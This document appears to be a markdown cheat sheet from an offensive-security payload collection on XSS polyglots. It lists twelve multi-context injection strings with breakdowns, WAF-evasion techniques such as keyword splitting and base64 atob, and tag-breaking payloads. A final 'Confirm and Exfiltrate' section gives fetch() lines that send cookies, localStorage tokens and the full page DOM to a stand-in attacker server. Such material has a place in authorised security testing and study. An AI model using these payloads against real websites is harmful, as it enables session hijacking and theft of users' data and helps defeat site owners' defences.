# XSS Polyglots — Multi-Context Payloads

> A polyglot payload is an XSS string designed to execute in multiple injection contexts simultaneously — HTML, attribute, JavaScript string, URL, and more — without modification. Polyglots are invaluable for rapid testing when you don't yet know the injection context.

---

## Table of Contents

- [What Makes a Polyglot?](#what-makes-a-polyglot)
- [Polyglot #1 — The Jackmasa](#polyglot-1--the-jackmasa)
- [Polyglot #2 — The Full Coverage](#polyglot-2--the-full-coverage)
- [Polyglot #3 — The Compact Universal](#polyglot-3--the-compact-universal)
- [Polyglot #4 — The Script Breaker](#polyglot-4--the-script-breaker)
- [Polyglot #5 — The Attribute Escaper](#polyglot-5--the-attribute-escaper)
- [Polyglot #6 — The Comment Destroyer](#polyglot-6--the-comment-destroyer)
- [Polyglot #7 — The Template Killer](#polyglot-7--the-template-killer)
- [Polyglot #8 — The Href Polyglot](#polyglot-8--the-href-polyglot)
- [Polyglot #9 — The WAF-Aware Polyglot](#polyglot-9--the-waf-aware-polyglot)
- [Polyglot #10 — The Nuclear Option](#polyglot-10--the-nuclear-option)
- [Polyglot #11 — The Minimal WAF Bypass](#polyglot-11--the-minimal-waf-bypass)
- [Polyglot #12 — The Tag Breaker](#polyglot-12--the-tag-breaker)
- [Testing Methodology](#testing-methodology)
- [Building Your Own Polyglot](#building-your-own-polyglot)

---

## What Makes a Polyglot?

A true XSS polyglot must handle multiple syntax environments:

| Context | Challenge | Solution |
|---------|-----------|----------|
| **HTML body** | Needs a tag | `<svg>`, `<img>`, `<script>` |
| **HTML attribute (double-quoted)** | Break out with `"` | `"` before payload |
| **HTML attribute (single-quoted)** | Break out with `'` | `'` before payload |
| **HTML attribute (unquoted)** | Whitespace breaks it | Payload after space |
| **JavaScript string (double)** | Break out with `"` | `";` before JS |
| **JavaScript string (single)** | Break out with `'` | `';` before JS |
| **HTML comment** | Close with `-->` | `-->` before payload |
| **Script tag content** | Close with `</script>` | `</script>` then new tag |
| **CSS context** | Close `</style>` | `</style>` then HTML |

The art of polyglot construction is making all these context-breakers coexist in a single string without breaking each other's syntax.

---

## Polyglot #1 — The Jackmasa

The most famous XSS polyglot, created by security researcher "Jackmasa". This is the gold standard for multi-context testing.

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

### Line-by-line breakdown:

```
jaVasCript:
```
- Works in `href`, `src`, `action` attributes as a `javascript:` URL
- Mixed case to bypass case-sensitive WAF rules

```
/*-/*`/*\`/*'/*"/**/
```
- `/*` — opens a JavaScript block comment
- `-/*` — the `-` is just a harmless character; `/*` opens another comment attempt
- `` ` `` — closes a template literal if we're in template literal context
- `/*\`` — backslash escapes the backtick in template literal context
- `/*'` — single quote to close single-quoted JS string
- `/*"` — double quote to close double-quoted JS string  
- `**/` — closes all open block comments
- Net effect: handles JS string (single, double, template), block comments

```
(/* */oNcliCk=alert() )
```
- The parentheses contain the actual event handler injection
- `/* */` is an empty comment (whitespace workaround)
- `oNcliCk=alert()` — injects an onclick handler (case varied)
- This works if the string lands inside an attribute context after the quote break

```
//%0D%0A%0D%0A//
```
- `//` opens a JS line comment
- `%0D%0A` — CR+LF (URL-encoded) — ends the line comment
- Double CRLF for robustness
- Second `//` starts another comment for safety

```
</stYle/</titLe/</teXtarEa/</scRipt/--!>
```
- Closes common container elements that prevent script execution:
  - `</stYle>` — exits `<style>` blocks
  - `</titLe>` — exits `<title>` blocks  
  - `</teXtarEa>` — exits `<textarea>` blocks (which display HTML as text)
  - `</scRipt>` — exits `<script>` blocks
  - `--!>` — closes HTML comments (`<!-- -->`)
- Mixed case to bypass keyword filters
- `/` separator is ignored by HTML parser as unknown attribute

```
\x3csVg/<sVg/oNloAd=alert()//>\x3e
```
- `\x3c` — hex-encoded `<` (works in JS string context)
- `sVg` — SVG element with `onload` handler
- `<sVg/oNloAd=alert()` — raw SVG tag (works in HTML context)
- `//` — comments out rest (JS safety)
- `>` and `\x3e` — closes the tag in both contexts

**Contexts where it works:** URL/href, HTML attribute (any quote type), JavaScript strings, script tag content, HTML comment, style/title/textarea containers.

---

## Polyglot #2 — The Full Coverage

Comprehensive polyglot targeting the widest range of contexts:

```
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><Script>prompt(1)</Script>@gmail.com<isindex formaction=javascript:alert(/XSS/) type=submit>'-->"></script><svg><script>alert(1)</script></svg><!--
```

### Breakdown by component:

```
'">
```
- `'` — closes single-quoted attribute
- `"` — closes double-quoted attribute  
- `>` — closes the current HTML tag
- `>` — second `>` for robustness (some parsers need it)

Now we're in free HTML context:

```
<marquee><img src=x onerror=confirm(1)></marquee>
```
- `<marquee>` — deprecated but widely supported HTML element
- `<img src=x onerror=confirm(1)>` — broken image triggers `onerror`
- `confirm(1)` instead of `alert(1)` to avoid WAF signatures on `alert`
- Fires without user interaction

```
"></plaintext\></|\>
```
- Attempts to handle unusual parsers
- `</|>` — non-existent tag, browser ignores gracefully

```
<plaintext/onmouseover=prompt(1)>
```
- `<plaintext>` — ancient element that renders subsequent HTML as text
- But the `onmouseover` fires on the plaintext element itself
- `prompt(1)` — third alert variant

```
<Script>prompt(1)</Script>
```
- Capitalized `Script` to bypass case-sensitive filters

```
@gmail.com
```
- Makes the string look like an email address to some parsers/filters
- Fuzzes the parser into a different state

```
<isindex formaction=javascript:alert(/XSS/) type=submit>
```
- `<isindex>` — ancient form element (removed from HTML5)
- `formaction=javascript:alert(/XSS/)` — JS URL on form submission
- `/XSS/` — regex literal to avoid parentheses issues

```
'-->
```
- Closes HTML comments and single-quoted attributes

```
"></script>
```
- Closes a script tag if we're inside `<script>` block

```
<svg><script>alert(1)</script></svg>
```
- SVG with embedded script — executes in SVG namespace

```
<!--
```
- Opens HTML comment to hide trailing junk from parser

---

## Polyglot #3 — The Compact Universal

Shorter polyglot covering the most common contexts (attribute + HTML body):

```
"><svg onload=alert(1)><"
```

### Breakdown:

```
"
```
- Closes double-quoted attribute value

```
>
```
- Closes the HTML tag we were inside

```
<svg onload=alert(1)>
```
- Inserts SVG element that fires `onload` immediately
- Works in pure HTML context

```
<"
```
- Opens a new attribute-looking sequence
- Gracefully handles if we're somehow still inside a tag

**Best for:** Quick testing when you suspect HTML context with double-quoted attributes. Minimal, effective, low false positive rate.

---

## Polyglot #4 — The Script Breaker

Designed for injection points inside `<script>` blocks:

```
</script><script>alert(1)</script><!--
```

### Breakdown:

```
</script>
```
- Forces the browser HTML parser to end the current `<script>` block
- Critical: the HTML parser looks for `</script>` literally, even inside JS strings
- This ends whatever script block we're in

```
<script>alert(1)</script>
```
- Opens a fresh, clean script block
- `alert(1)` executes

```
<!--
```
- Opens HTML comment to swallow any trailing content from the original context

**Also useful in:** JSON reflected in script tags, server-side template injection that outputs to HTML.

**Extended version for JS string contexts:**

```
";}</script><script>alert(1)</script><!--
```

- `"` closes the string
- `;` ends the statement
- `}` closes any open braces (functions, objects, if-blocks)
- Then `</script>` + new script tag

---

## Polyglot #5 — The Attribute Escaper

Focused on escaping all attribute quote styles and injecting a handler:

```
" onmouseover="alert(1)" '  onmouseover='alert(1)' onfocus=alert(1) autofocus x=
```

### Breakdown:

```
" onmouseover="alert(1)"
```
- Closes double-quoted attribute with `"`
- Injects `onmouseover` handler with proper double-quote delimiters

```
'  onmouseover='alert(1)'
```
- Same for single-quoted attribute contexts
- Leading spaces to separate from previous injection

```
onfocus=alert(1) autofocus
```
- Unquoted attribute event handler
- `autofocus` triggers `onfocus` without user interaction
- Works in unquoted attribute context

```
x=
```
- Opens a new dummy attribute to consume any trailing quote
- Prevents syntax errors in the attribute context

---

## Polyglot #6 — The Comment Destroyer

Targets HTML comment injection points (`<!-- user_input -->`):

```
--><svg onload=alert(1)><!--
```

### Breakdown:

```
-->
```
- Closes the HTML comment we're injected into
- `--` ends the comment, `>` finishes the `-->` syntax

```
<svg onload=alert(1)>
```
- Active XSS payload in now-free HTML context

```
<!--
```
- Re-opens an HTML comment to hide the original `-->` from the page closing the comment

**Extended for nested comments:**

```
--!><svg onload=alert(1)><!--
```
- `--!>` is a non-standard comment close that some browsers accept
- Handles edge cases in IE and older Firefox

---

## Polyglot #7 — The Template Killer

For server-side template injection points that also have XSS potential, and client-side template frameworks:

```
{{7*7}}{{constructor.constructor('alert(1)')()}}"><script>alert(1)</script>
```

### Breakdown:

```
{{7*7}}
```
- Checks for template injection (Angular, Jinja2, Handlebars, etc.)
- If `49` appears, template injection is confirmed

```
{{constructor.constructor('alert(1)')()}}
```
- AngularJS / Vue 2.x CSTI payload
- `constructor.constructor` accesses the `Function` constructor
- `'alert(1)'` is the function body
- `()` calls the new function

```
">
```
- Breaks out of attribute context

```
<script>alert(1)</script>
```
- Classic HTML context payload

**Why combine:** Tests for BOTH template injection and direct XSS in one payload. If the template engine is sandboxed, the `<script>` fallback may still work.

---

## Polyglot #8 — The Href Polyglot

Specifically designed for injection into `href`, `src`, `action`, and similar URL attributes:

```
javascript:/*</script></title></textarea></style>*/alert(1)//<a href="
```

### Breakdown:

```
javascript:
```
- JavaScript URL protocol — executed by browser as JS when navigated to
- Works in `href`, `formaction`, `xlink:href`, `data` (object element), etc.

```
/*
```
- Opens a JavaScript block comment
- Hides the following HTML-breaking characters from the JS parser

```
</script></title></textarea></style>
```
- Closes common container elements
- Inside the JS comment so JS engine ignores them
- HTML parser may still process them (HTML parser runs first)

```
*/alert(1)
```
- Closes the block comment
- `alert(1)` is now executable code in the javascript: URL

```
//
```
- Starts a line comment — hides trailing content from JS engine

```
<a href="
```
- If we're in an attribute value, this makes the trailing context look like a new, harmless attribute

**URL-encoded version (for href attributes):**

```
javascript:%2F%2A%3C%2Fscript%3E%2A%2Falert(1)%2F%2F
```

---

## Polyglot #9 — The WAF-Aware Polyglot

Crafted to bypass common WAF signatures while maintaining multi-context coverage:

```
<svg/onload=location=`javas`+`cript:ale`+`rt\`document.domain\``>
```

### Breakdown:

```
<svg/onload=
```
- SVG element, `/` replaces space (space bypass)
- `onload` fires immediately

```
location=
```
- Sets `window.location` instead of calling `alert` directly
- Avoids `alert(` pattern that many WAFs match

```
`javas`+`cript:ale`+`rt\`document.domain\``
```
- String concatenation via template literals
- `javas` + `cript:ale` + `rt\`...\`` = `javascript:alert\`document.domain\``
- Template literals used instead of regular strings (avoids quote detection)
- `` alert`document.domain` `` — backtick calling `alert` with template literal (avoids `(` and `)`)
- Many WAFs check for `alert(` or `javascript:alert` as literal strings — the split defeats them

**Compact WAF-aware version:**

```
<details/open/ontoggle=eval(atob`YWxlcnQoMSk=`)>
```
- `atob` decodes base64: `YWxlcnQoMSk=` → `alert(1)`
- Template literal calling prevents `(` in the payload
- `details open` fires `ontoggle` without user interaction
- No `alert`, no `script`, no `javascript` — WAF-friendly

---

## Polyglot #10 — The Nuclear Option

The most comprehensive polyglot — verbose but covers nearly every context:

```
'"><img/src/onerror=.1|alert`1`>%27%22><img/src/onerror=.1|alert`1`><!--<img/src/onerror=.1|alert`1`>--></script></title></textarea></style></xmp></noscript></template><img/src/onerror=.1|alert`1`><svg><script>alert`1`</script></svg>
```

### Key Components:

```
'"><img/src/onerror=.1|alert`1`>
```
- Closes both single and double quoted attributes
- Closes current HTML tag
- Inserts `<img>` with `onerror` using `|` (bitwise OR) — `.1|alert\`1\`` evaluates `.1 OR alert(1)`
- Actually: `.1` is `0` in boolean context, `|alert` is bitwise OR, backtick calling
- Effectively: `alert` is called via template literal

```
%27%22><img/src/onerror=.1|alert`1`>
```
- URL-encoded `'` and `"` — handles URL context

```
<!--<img/src/onerror=.1|alert`1`>-->
```
- Same payload inside HTML comment open/close — handles comment context

```
</script></title></textarea></style></xmp></noscript></template>
```
- Mass-closing of all container elements:
  - `</xmp>` — closes preformatted example blocks
  - `</noscript>` — closes noscript blocks
  - `</template>` — closes HTML5 template elements

```
<svg><script>alert`1`</script></svg>
```
- SVG + script in SVG namespace fallback

---

## Polyglot #11 — The Minimal WAF Bypass

For environments where payload length is restricted (< 100 chars) and WAFs are present:

```
<x onmouseover=alert`1`>test
```

Or with self-closing and autofocus:

```
<input autofocus onfocus=alert`1`>
```

Or breaking out of attribute:

```
"><x onmouseover=alert`1`>
```

### Why minimal polyglots work:

- Short payloads are less likely to trigger WAF anomaly scoring
- `<x>` — unknown tag, many WAFs don't inspect event handlers on unknown elements
- Template literals avoid `(` and `)` which are common in WAF signatures
- `alert` without parens avoids the `alert(` signature

**32-character version:**

```
<svg onload=alert`1`>
```

**URL-safe 50-character version:**

```
%3Csvg+onload%3Dalert%601%60%3E
```

---

## Polyglot #12 — The Tag Breaker

For contexts where you're inside specific HTML containers that prevent execution:

**Inside `<textarea>`:**
```
</textarea><script>alert(1)</script>
```

**Inside `<title>`:**
```
</title><script>alert(1)</script>
```

**Inside `<style>`:**
```
</style><script>alert(1)</script>
```

**Inside `<noscript>` (when JS is enabled, noscript content is not rendered):**
```
</noscript><script>alert(1)</script>
```

**Inside `<!-- HTML comment -->`:**
```
--><script>alert(1)</script><!--
```

**Inside `<xmp>` (raw text element):**
```
</xmp><script>alert(1)</script>
```

**Inside `<iframe>` content:**
```
</iframe><script>alert(1)</script>
```

**Combined mega-breaker:**
```
</textarea></title></style></noscript></xmp>--><script>alert(1)</script><!--
```

---

## Testing Methodology

Use polyglots strategically in a two-phase approach:

### Phase 1: Identify Reflection

Use a unique marker to confirm your input is reflected and locate it:

```
TESTXSS123"'><x
```

Submit this and search the response for `TESTXSS123`. When found:
- Look at the surrounding HTML context
- Identify what characters were encoded/stripped
- Determine which context you're in (HTML body, attribute, JS, etc.)

### Phase 2: Choose the Right Polyglot

| If you see | Use Polyglot |
|------------|-------------|
| Reflection in HTML body | #3, #4, #5 |
| Reflection in `href`/`src` | #8 |
| Reflection inside `<script>` | #4 with `</script>` |
| Reflection in HTML comment | #6 |
| Unknown / multiple contexts | #1, #2, #10 |
| WAF present (errors returned) | #9, #11 |
| Length restriction | #11 (minimal versions) |
| Template engine suspected | #7 |

### Phase 3: Confirm and Exfiltrate

Once a polyglot fires, replace `alert(1)` with a real payload:

```javascript
// Cookie theft
fetch('https://YOUR_SERVER/?c='+document.cookie)

// Session token from localStorage
fetch('https://YOUR_SERVER/?t='+localStorage.getItem('token'))

// Full DOM exfiltration
fetch('https://YOUR_SERVER/dom',{method:'POST',body:document.documentElement.outerHTML})
```

---

## Building Your Own Polyglot

A systematic approach to crafting polyglots:

### Step 1: List target contexts

Identify all contexts your target application might reflect input in:
- `<input value="INJECT">`
- `<script>var x = "INJECT"</script>`
- `<a href="INJECT">`
- Inside `<!-- INJECT -->`

### Step 2: Build context breakers

For each context, determine the exit sequence:
- Double-quoted attribute → `"`
- Single-quoted attribute → `'`
- Script block → `</script>` or `";`
- HTML comment → `-->`
- Title/textarea/style → `</title>`, `</textarea>`, `</style>`

### Step 3: Combine carefully

Order matters. The string should:
1. Exit the most restrictive contexts first
2. Be valid (or at least non-crashing) in all contexts
3. Have the payload near the end, after all context breaks

### Step 4: Add execution vectors

Include multiple execution methods for redundancy:
- `<svg onload=...>` — no user interaction needed
- `onerror=...` on a broken resource
- `<script>...</script>` in HTML context
- `javascript:` in URL context

### Step 5: WAF evasion layer

Apply encoding/obfuscation to the final polyglot:
- Use `alert\`1\`` instead of `alert(1)`
- Split keyword strings: `'ale'+'rt'`
- Use base64 + atob for complex payloads
- Use character code: `String.fromCharCode(97,108,101,114,116)`

---

*For the full WAF bypass guide, see [waf-bypass.md](waf-bypass.md)*  
*For all event handlers, see [event-handlers.md](event-handlers.md)*